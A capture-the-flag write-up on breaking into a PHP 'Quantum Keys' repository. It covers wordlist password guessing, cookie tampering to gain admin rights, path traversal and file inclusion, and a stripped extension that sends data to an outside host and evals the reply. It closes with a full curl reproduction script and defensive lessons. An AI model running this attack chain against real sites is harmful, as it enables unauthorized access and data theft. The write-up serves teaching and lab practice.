- **Category:** Web / broken authentication, broken access control, file inclusion, binary analysis
- Entry point

`http://quantum-keys-repository.nren.tcc`

- **Root cause:** A PHP extension named decryptor performs no cryptography. It POSTs the ciphertext to a hard-coded third-party host and passes the reply to `zend_eval_string`. The decrypted payload is written to suppress itself when executed, so the flag is only visible to a client that reads the oracle's answer instead of running it.
- **Skills:** Policy-guided password attack, cookie tampering, PHP local file inclusion, path traversal, ELF string and disassembly analysis

<p class="flag"><span>Flag</span><code>FLAG{xQsB-mGHP-PHNC-FMMN}</code></p>

## The brief

The administrator of the Quantum Keys repository disappeared during an experiment — a flash, a fluctuation, a quantum implosion — and the area is now off limits. The repository itself survived. The task is to find the right key, work out how it works, and decrypt the key documents.

Two hints come with it. Everything under `nren.tcc` is reachable only over the event VPN, and the administrator used the standard admin login with a password built from the login name plus at least one special character and at least one number.

That second hint is not flavour text. It does not describe a hash to crack. It describes a generator for a wordlist of a few thousand entries, and it is the whole of the first step.

## Step 0 — Getting onto the .tcc network

`.tcc` is an internal TLD and resolves only through the event VPN, so connectivity comes before the challenge. This host had no OpenVPN client, so I raised the tunnel inside a container, which also keeps the pushed routes away from an unrelated VPN already active on the machine.

```
MSYS_NO_PATHCONV=1 docker run -d --name tc-vpn --cap-add=NET_ADMIN \
    --device /dev/net/tun -v "./thecatch:/work:ro" alpine sleep infinity
docker exec tc-vpn apk add --no-cache openvpn curl bind-tools python3 binutils
docker exec tc-vpn sh -c 'cd /work && openvpn --config ctfd_ovpn.ovpn \
    --disable-dco --daemon --log /tmp/ovpn.log'
# PUSH_REPLY: route 10.99.0.0/16, route 10.100.0.0/16, dhcp-option DNS 10.99.0.1
docker exec tc-vpn sh -c 'echo nameserver 10.99.0.1 > /etc/resolv.conf'
```

One caveat cost real time here and is worth recording. Alpine's musl resolver queries every nameserver in `/etc/resolv.conf` in parallel and takes the first reply that arrives. With a public resolver listed alongside the pushed `10.99.0.1`, its NXDOMAIN for a `.tcc` name regularly wins the race, and lookups fail now and then — curl succeeding while Python fails on the same host, seconds apart. Pin the file to the pushed resolver alone.

```
$ getent hosts quantum-keys-repository.nren.tcc
10.99.26.13
```

## Step 1 — One page, no side doors

The target is Apache/2.4.68 (Debian) serving PHP: a Bootstrap login form, a PHP session cookie and a CSRF token. A sweep for the usual secondary entry points finds nothing at all.

```
200   index.php                                        (2527 B)
403   .htaccess      /server-status
404   robots.txt     .git/HEAD     .git/config    login.php
      dashboard.php  keys.php      download.php   files.php
      admin.php      backup.zip    /repo/  /keys/  /docs/  /api/
                                       (all the same 334 B error page)
```

There is no second door. The login is the challenge.

## Step 2 — The password policy is the wordlist

Username `admin`, and the policy gives the shape of the password directly: the login name, at least one special character, at least one number. Expanding that — three capitalisations, about thirty special characters, single digits and common number chunks, in both orders plus wrapped variants — produces roughly nine thousand candidates. A failed attempt is a stable string, so detection is trivial.

```
<div class="alert alert-danger" role="alert">
  Invalid username or password.
</div>
```

A practical note: the CSRF token is bound to the session rather than to the individual request, so a single token can be reused for an entire run. Each worker needs one GET to establish a session and can then POST continuously.

```
[*] 9216 candidates
[+] SUCCESS password='admin#1234'
```

Confirmed afterwards from the Apache environment, which carries `APP_USERNAME` and `APP_PASSWORD` in clear.

Second pitfall worth recording. A successful login answers 302 to `system.php`, not 200. A client that follows redirects renders the dashboard and looks correct, but any later request to `/` shows the login form again and reads like a broken session. It is not. `index.php` only ever renders the form, and the authenticated application lives entirely at `system.php`.

```
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=52ee886a1b81e2d765f9130660eac12e; path=/
Set-Cookie: permissions=user; Max-Age=3000; path=/
Location: system.php
```

## Step 3 — The authorisation decision is in a cookie

That second cookie is the whole access control model. `system.php` keeps authentication in the session and authorisation in a value the client owns:

```
if (!isset($_SESSION['logged']) || !isset($_COOKIE['permissions'])
    || !in_array($_COOKIE['permissions'], ['user', 'admin'])) {
  header('Location: index.php'); exit;
}
...
if ($section == 'repository') {
  if ($_COOKIE['permissions'] == 'admin') { $sectionFilename = 'repository'; }
  else { http_response_code(403); exit('Access denied.'); }
}
```

The session proves you logged in. The cookie decides what you may do. Rewriting `permissions=user` to `permissions=admin` turns the 403 on `?section=repository` into a working file manager. The navigation entry for it is not even removed for ordinary users, only hidden with a CSS class.

## Step 4 — The file manager hands over the source

The repository section browses with `&dir=` and reads files with `&download=`. Meanwhile the Management tab is broken, and its error message discloses the include root for free:

```
require(/var/www/html/public/../includes/management.inc.php):
    Failed to open stream: No such file or directory in
    /var/www/html/public/system.php on line 44
```

Pointing the file manager at that directory returns the application's own includes:

```
$ dir=/var/www/html/includes
homepage.inc.php   phpinfo.inc.php   repository.inc.php
settings.inc.php   templates/
```

Every one of them is a single call, and none of them contains readable code:

```
<?php
  decrypt_payload('bGy6hn9KqdMkvkiYdGLNfHgqWNbSCQ/fX8mePlUzZlOHKS5mB90etSey...');
```

## Step 5 — Two bugs in system.php

The first is a single line. The dispatcher validates the requested section, and then throws the validated result away:

```
if ($section == 'repository')   { ...admin check... $sectionFilename = 'repository'; }
else if ($section == 'settings') { $sectionFilename = 'settings'; }
$sectionFilename = $_GET['section'];        // <-- overwrites the validated value
$sectionFilepath = __DIR__ . '/../includes/';
$sectionFilename .= '.inc.php';
require $sectionFilepath . $sectionFilename;
```

The 403 branch still fires, so the check is not entirely dead. But anything that is not exactly `repository` flows straight into `require()` with only a `.inc.php` suffix appended. Note that `php://filter` is no help here: a stream wrapper has to begin the string, and the fixed `includes/` prefix sits in front of it. Traversal is the only lever, and it is enough.

The second bug is in the file manager. `dir` is only checked for the right prefix, so a path that starts inside the web root passes validation and may then climb out of it:

```
$ dir=/var/www/html/includes/..
includes/    public/    secret/          <-- not linked from anywhere
$ dir=/var/www/html/../../../usr/local/etc/php/conf.d
docker-php-ext-decryptor.ini   docker-php-ext-opcache.ini
docker-php-ext-sodium.ini      security.ini
```

The undocumented `secret/` directory holds exactly one file, `flag.inc.php`, in the same shape as all the others. Including it through the first bug runs it, and the answer is not the flag:

```
$ GET /system.php?section=../secret/flag      (cookie: permissions=admin)
SECURITY POLICY: CODE EXECUTION DISABLED
```

## Step 6 — decrypt\_payload is not a cipher

Everything now depends on one unknown function. phpinfo names its provider, and because `phpinfo.inc.php` exists in the includes directory it can simply be requested as a section:

```
$ GET /system.php?section=phpinfo
Additional .ini files parsed  /usr/local/etc/php/conf.d/docker-php-ext-decryptor.ini
Additional Modules            decryptor
disable_functions             exec,passthru,shell_exec,system,proc_open,popen,pcntl_exec
APP_USERNAME / APP_PASSWORD   admin / admin#1234
```

The same traversal pulls the module itself off the server:

```
$ dir=/var/www/html/../../../usr/local/lib/php/extensions/no-debug-non-zts-20240924
decryptor.so   opcache.so   sodium.so
$ file decryptor.so
ELF 64-bit LSB shared object, x86-64, dynamically linked, stripped   (14616 bytes)
```

Fourteen kilobytes, stripped. Its imports answer the question before any disassembly does:

```
$ strings -n 5 decryptor.so
zif_decrypt_payload
curl_easy_init      curl_slist_append     curl_easy_setopt
curl_easy_escape    curl_easy_perform     curl_easy_cleanup
zend_eval_string
X-Operator-Key: %s
data=%s
C7u1EVybH9YtCyphbi73yqvUndSYHkUqzkQdnbWHjkY
http://coolhacker124.tcc:5005/decrypt
```

There is no cryptographic primitive linked into this module at all, not even libsodium, which is loaded into the very same PHP. The disassembly confirms the shape exactly: build one header from the embedded operator key, URL-escape the ciphertext into `data=`, POST it to the hard-coded host, and hand the response body to `zend_eval_string`.

This is the “different spin location” the brief jokes about. The repository's own decryptor is a network client that talks to an outside machine called coolhacker124 and executes whatever it sends back. Finding the right key means finding the operator key baked into this binary.

## Step 7 — Read the oracle instead of executing it

`coolhacker124.tcc` resolves to `10.99.26.124` and runs a gunicorn service. `/` answers 404, but `/decrypt` is live. The SECURITY POLICY message was never the extension refusing to work. It is the decrypted PHP doing precisely what it was written to do:

```
$ curl -s http://coolhacker124.tcc:5005/decrypt \
    -H "X-Operator-Key: C7u1EVybH9YtCyphbi73yqvUndSYHkUqzkQdnbWHjkY" \
    --data-urlencode "data=ARnzLEyOBzP8Nid50h3l3/wsVvkrqY90fsGXUWeMKo2J...r5fh0HTn"
echo "SECURITY POLICY: CODE EXECUTION DISABLED"; exit;
$flag = "FLAG{xQsB-mGHP-PHNC-FMMN}"; echo $flag;
```

The guard sits in the plaintext, ahead of the assignment, so executing the payload can never print the flag no matter how it is included. Reading the oracle's reply as data gives it up on the first request.

## Why this works — and the lesson

Five independent decisions had to line up:

Authentication and authorisation were stored in different places. Whether you are logged in lived in the session; what you are allowed to do lived in a cookie the client can edit. Roles belong on the server side of that boundary.

Validation was performed and then overwritten. `$sectionFilename = $_GET['section'];` undoes the entire branch above it. This is the kind of defect that survives review because the correct- looking code is right there, a few lines up.

A prefix comparison is not a path check. `/var/www/html/../../../etc` starts with the web root and still lands in `/etc`. Canonicalise with `realpath()` first, then compare.

The decryptor was a network client wearing a cipher's name. A 14 KB native extension that links curl and `zend_eval_string` but no crypto library has already told you what it does. Opaque binary dependencies deserve the same scrutiny as remote ones, because that is what they may turn out to be.

Do not let the target choose how its own data is interpreted. The payload was deliberately built so that running it suppresses the secret. The same bytes, read rather than executed, hand it straight over, and the server offered that reading to anyone holding the key it ships with.

## Carried forward

`coolhacker124.tcc` (`10.99.26.124`) is a live host running a Flask/gunicorn service on port 5005 that will decrypt for any client presenting the operator key. The other payloads — repository, settings, homepage, phpinfo — decrypt the same way and are the application's real source.

`management.inc.php` is linked by the navigation but absent from `includes/`: the only section that is advertised and missing.

The operator key `C7u1EVybH9YtCyphbi73yqvUndSYHkUqzkQdnbWHjkY` is 43 characters, the length of an unpadded base64url encoding of 32 bytes.

## Appendix — reproduce from a clean machine

Verified end to end: from an empty container to the flag, with no manual steps.

```
# 1. raise the tunnel
MSYS_NO_PATHCONV=1 docker run -d --name tc-vpn --cap-add=NET_ADMIN \
    --device /dev/net/tun -v "$PWD:/work:ro" alpine sleep infinity
docker exec tc-vpn apk add --no-cache openvpn curl
docker exec tc-vpn sh -c 'cd /work && openvpn --config ctfd_ovpn.ovpn \
    --disable-dco --daemon --log /tmp/ovpn.log; sleep 10'
docker exec tc-vpn sh -c 'echo nameserver 10.99.0.1 > /etc/resolv.conf'
# 2. log in, promote the cookie, read the payload, ask the oracle
docker exec tc-vpn sh -c '
B=http://quantum-keys-repository.nren.tcc
C=$(curl -s -c /tmp/j "$B/" | grep -oE "[a-f0-9]{64}")
curl -s -b /tmp/j -c /tmp/j -o /dev/null -d login=1 \
     --data-urlencode "csrf=$C"             --data-urlencode "username=admin" \
     --data-urlencode "password=admin#1234" "$B/"
SID=$(awk "/PHPSESSID/{print \$7}" /tmp/j)
CT=$(curl -s -H "Cookie: PHPSESSID=$SID; permissions=admin" \
     "$B/system.php?section=repository&dir=/var/www/html/secret\
&download=flag.inc.php" | grep -oE "[A-Za-z0-9+/=]{100,}")
curl -s http://coolhacker124.tcc:5005/decrypt \
     -H "X-Operator-Key: C7u1EVybH9YtCyphbi73yqvUndSYHkUqzkQdnbWHjkY" \
     --data-urlencode "data=$CT" | grep -oE "FLAG\{[^}]+\}"
'
FLAG{xQsB-mGHP-PHNC-FMMN}
```

> Two things will silently break this if changed. curl's `-H "Cookie: ..."` replaces the jar's header rather than adding to it, so the session id and the forged permissions value have to travel in the same header. And on Windows / Git Bash, MSYS rewrites arguments that look like Unix paths, so `--device /dev/net/tun` is mangled into a Windows path and `docker run` fails; prefix the command with `MSYS_NO_PATHCONV=1` or write the device as `//dev/net/tun`.
